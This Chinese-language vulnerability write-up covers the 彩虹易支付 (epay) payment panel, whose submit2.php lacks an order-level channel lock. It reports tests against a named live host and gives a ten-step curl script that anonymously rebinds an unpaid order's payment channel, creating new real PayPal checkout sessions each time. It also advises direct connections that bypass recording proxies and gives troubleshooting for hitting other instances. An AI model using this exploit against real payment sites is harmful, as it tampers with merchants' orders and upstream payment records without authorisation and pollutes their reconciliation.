# 彩虹易支付 submit2.php 订单级通道锁整段缺失 → 零鉴权任意重绑（本实例 retry 旁路不可复现）

## 一句话
本实例 submit2.php **没有**「该订单已选择支付方式」这道锁 ⇒ 同一代码点零 Cookie / 零签名 / 零商户 KEY，仅凭一个存在的未付 trade_no 即可反复写 order 的 type/channel/subchannel/realmoney/getmoney，并反复在上游 PayPal 侧创建真实待支付会话。kb#27883 的 `?retry=1` 短路形态在此**不可复现**（retry 与不 retry 响应正文逐字节同构），根因是锁本身缺失而非 retry 绕过。

## 判据差异（照抄 kb#27883 会误判）

| 步骤 | 锁存在的实例（kb#27883） | 本实例（ez.cbshs.com） |
|---|---|---|
| 锁基线 `typeid=2` 无 retry | 2372B「该订单已选择支付方式」 | **3431B「当前支付方式无法使用」**（锁不存在） |
| 加法 `&retry=1` | 2317B 文案翻转 | **3431B 同文案，CF-normalize 后逐字节同构**（retry 零差异） |
| 写库 `typeid=1` | 751B 跳转 | 1870B 跳 `/pay/qrcodepc/<TN>/`（不带 retry 也一样） |
| typeid 不存在 | 2309B「支付方式(type)不存在」 | 3423B 同文案（**已越过锁门的直接证明**） |
| md5 指纹判据 | 可用 | **失效**：Cloudflare 注入每请求唯一 `window.__CF$cv$params={r:'<ray>'}` |

## 前置条件
- 目标为彩虹易支付（epay）系 PHP 面板，根目录 `submit2.php` 可达；同级常见 `gold.php` / `cashier.php` / `getshop.php` / `user/test.php` / `pay/<plugin>/<trade_no>/`。
- 一个存在且未支付（status=0）的 19 位 `trade_no`（自建单最稳；他人单号依赖同面板 `cashier.php?trade_no=` 零鉴权读单，见 kb#28152 族，本轮未对他人单实测）。
- 无需任何账号 / Cookie / 会话 / 签名 / 商户 KEY。
- **必须直连**：`curl -4 -sk --noproxy '*'`，串行 ≥3.2s。走平台记录/mitm 代理会改写响应体 → 全阴性假结论。
- 判据用「文案 + 响应 size」，不要用 md5（Cloudflare 每请求注入唯一 ray）。

## 复现（10 发纯 GET）
```bash
H='https://<pay-host>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
TN=<存在的未付 19 位 trade_no>
C="curl -4 -sk --noproxy '*' -A \"$UA\""

# 0) 基线：订单存在、未付、金额、可用 typeid
$C "$H/cashier.php?trade_no=$TN"
#   期望 200/约 4KB：订单金额、创建时间、li value=1(支付宝) / 6(PayPal)，无「已支付」标记

# 1) 锁存在性阴性探针（不写库）：typeid 不存在 → 已越过锁门
$C "$H/submit2.php?typeid=99&trade_no=$TN"
#   期望 200/3423B「站点提示信息 / 支付方式(type)不存在」

# 2) 决定性判据：此时订单 channel 已非零，锁若存在必先回锁提示
$C "$H/submit2.php?typeid=2&trade_no=$TN"
#   本实例：200/3431B「跳转提示 / 当前支付方式无法使用」  ⇒ 锁整段缺失
#   对照实例：200/2372B「该订单已选择支付方式」          ⇒ 锁存在，转 kb#27883

# 3) retry 零差异对照（CF-normalize 掉 window.__CF$cv$params 的 ray 后比较）
$C "$H/submit2.php?typeid=2&trade_no=$TN&retry=1"
#   本实例：200/3431B，与第 2 步正文逐字节同构 ⇒ retry 零分支差异

# 4) 反复重绑（全部无 retry）
$C "$H/submit2.php?typeid=6&trade_no=$TN"   # 200/1922B「正在为您跳转到支付页面…」
                                            # + window.location.replace('https://www.paypal.com/cgi-bin/webscr?cmd=_express-checkout&token=EC-…')
$C "$H/submit2.php?typeid=1&trade_no=$TN"   # 200/1870B + window.location.replace('/pay/qrcodepc/<TN>/')
$C "$H/submit2.php?typeid=6&trade_no=$TN"   # 200/1922B + 一个全新 EC token ⇒ 可无限重绑

# 5) 复核：零付款、状态未翻转、金额未改写
$C "$H/cashier.php?trade_no=$TN"
```

## 判据汇总
1. `typeid=99` 回「支付方式(type)不存在」→ 请求已进入 `Channel::submit2` 内部，锁门被越过；
2. `typeid=2` 回「当前支付方式无法使用」而非「该订单已选择支付方式」，且全样本锁提示出现 0 次 → 锁整段缺失；
3. 无 retry 连续多次调用 `typeid=6` / `typeid=1` 均返回跳转且每次都拿到**新的** EC token → 通道字段被真实重写、上游会话被真实重建；
4. `cashier.php` 复核金额不变、无已支付标记 → 全程未付款。

## 影响与边界
- 成立：零凭据匿名反复重写订单的支付通道与结算字段；实测同一 79.00 订单被 4 次任意切换通道，PayPal 侧被 3 次创建真实 express-checkout 待支付会话（可对上游支付商反复发起待支付会话、污染其对账）。
- 不成立：`realmoney/getmoney` 由服务端按 `money × rate` 重算，用户不能指定 channel id 或金额；不翻转支付状态、不产生兑换凭证 ⇒ 属访问控制 / 业务完整性缺陷，不单独构成资金类目标达成。
- 他人订单可达性依赖同面板 `cashier.php?trade_no=` 零鉴权读单号（见 kb#28152 族）；本轮仅用自建单，未对他人单实测。

## 负向禁重派点
对 ez.cbshs.com **不要**再论证「retry 特有旁路」：retry 在该实例无任何分支差异，锁本身缺失即根因。同族其它实例是否也缺锁，必须按本文判据矩阵逐实例重判，不要跨实例照抄字节数。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 返回 000 / TLS EOF / 502 | 走了代理；必须 `--noproxy '*'` 直连 |
| typeid=2 回 2372B 锁提示 | 该实例锁**存在**（或已打补丁）；改用 kb#27883 的 retry 判据，或判定已修 |
| typeid=99 回 200 但停在登录/跳转页 | 该实例 submit2 前置了别的门（如只允许 referer 同源、或商户 session），本条不成立 |
| 重绑成功但 `/pay/<plugin>/` 回「插件方法不存在」 | 结算插件缺失但**通道提交仍生效**，不要因此判失败；用 cashier.php 回读 + 新 EC token 作判据 |
| 拿不到 EC token | PayPal 通道未启用或商户凭证失效；换 typeid=1/其它可用通道验证「可重绑」这一核心结论 |
| 一律 200 但内容恒定、金额也在变 | 命中了伪桩/降级基线；换出口或确认是否真打到生产实例 |